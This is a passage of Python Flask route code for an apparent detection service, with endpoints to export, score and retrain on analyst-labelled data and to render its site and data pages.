    stats = cd.custom_stats(
        last_trained_at=meta.get("trained_at"),
        trained_custom_count=meta.get("analyst_custom_rows"),
    )
    sw.log_activity("custom_data", f"{_actor()} removed training sample {entry_id}", None)
    return _ok(removed=True, stats=stats)


@bp.route("/api/v1/web/custom-data/export")
def custom_data_export():
    if (lim := _rate_limit(suffix="report")):
        return lim
    content = cd.export_jsonl()
    return Response(
        content,
        mimetype="application/x-ndjson; charset=utf-8",
        headers={"Content-Disposition": 'attachment; filename="analyst_data.jsonl"', "Cache-Control": "no-store"},
    )


@bp.route("/api/v1/web/custom-data/score", methods=["POST"])
def custom_data_score():
    if (g_csrf := _csrf_guard()):
        return g_csrf
    if (deny := _require_role("analyst")):
        return deny
    if (lim := _rate_limit(suffix="analyze")):
        return lim
    d = request.get_json(silent=True) or {}
    if not isinstance(d, dict):
        return _err("JSON object expected.")
    try:
        limit = _int_param(d.get("limit"), 200, 1, 500, "limit")
    except ValueError as exc:
        return _err(str(exc))
    listing = cd.list_entries(
        label=d.get("label") or None,
        family=d.get("family") or None,
        q=(d.get("q") or "")[:100] or None,
        limit=limit,
    )
    det = get_detector()
    scores = cd.score_entries(listing["entries"], det)
    matched = sum(1 for s in scores if s["matches_label"])
    return _ok(
        scores=scores,
        detector_ready=det.ready,
        model_version=det.version,
        total_scored=len(scores),
        matched_label=matched,
        accuracy=round(matched / len(scores), 4) if scores else None,
    )


@bp.route("/api/v1/web/retrain", methods=["POST"])
def retrain_model():
    if (g_csrf := _csrf_guard()):
        return g_csrf
    if (deny := _require_role("analyst")):
        return deny
    if (lim := _rate_limit(suffix="retrain")):
        return lim
    d = request.get_json(silent=True) or {}
    if not isinstance(d, dict):
        return _err("JSON object expected.")
    inc_fb = bool(d.get("include_feedback", True))
    inc_extra = bool(d.get("include_extra", True))
    mgr = cd.get_retrain_manager()
    started, msg = mgr.start(include_feedback=inc_fb, include_extra=inc_extra, actor=_actor())
    if not started:
        return jsonify({"success": False, "error": msg, "retrain": mgr.status()}), 409
    return jsonify({"success": True, "message": msg, "retrain": mgr.status()}), 202


@bp.route("/api/v1/web/retrain/status")
def retrain_status():
    if (lim := _rate_limit(suffix="web_read")):
        return lim
    meta = load_metadata()
    stats = cd.custom_stats(
        last_trained_at=meta.get("trained_at"),
        trained_custom_count=meta.get("analyst_custom_rows"),
    )
    det = get_detector()
    return _ok(
        retrain=cd.get_retrain_manager().status(),
        model=meta,
        detector_ready=det.ready,
        custom=stats,
    )


@bp.route("/sites")
def sites_page():
    return render_template("sites.html", active_page="sites", sites=_visible_sites(), meta=load_metadata(), base_url=_base_url())


@bp.route("/data")
def data_page():
    meta = load_metadata()
    stats = cd.custom_stats(
        last_trained_at=meta.get("trained_at"),
        trained_custom_count=meta.get("analyst_custom_rows"),
    )
    return render_template(
        "data.html",
        active_page="data",
        sites=_visible_sites(),
        meta=meta,
        stats=stats,
        families=cd.ALLOWED_FAMILIES,
        methods=cd.ALLOWED_METHODS,
        retrain=cd.get_retrain_manager().status(),
    )


def register(app) -> None:
    app.register_blueprint(bp)
    sw.init_web_db()
    sw.purge(settings.retention_days)
    get_pipeline().start()
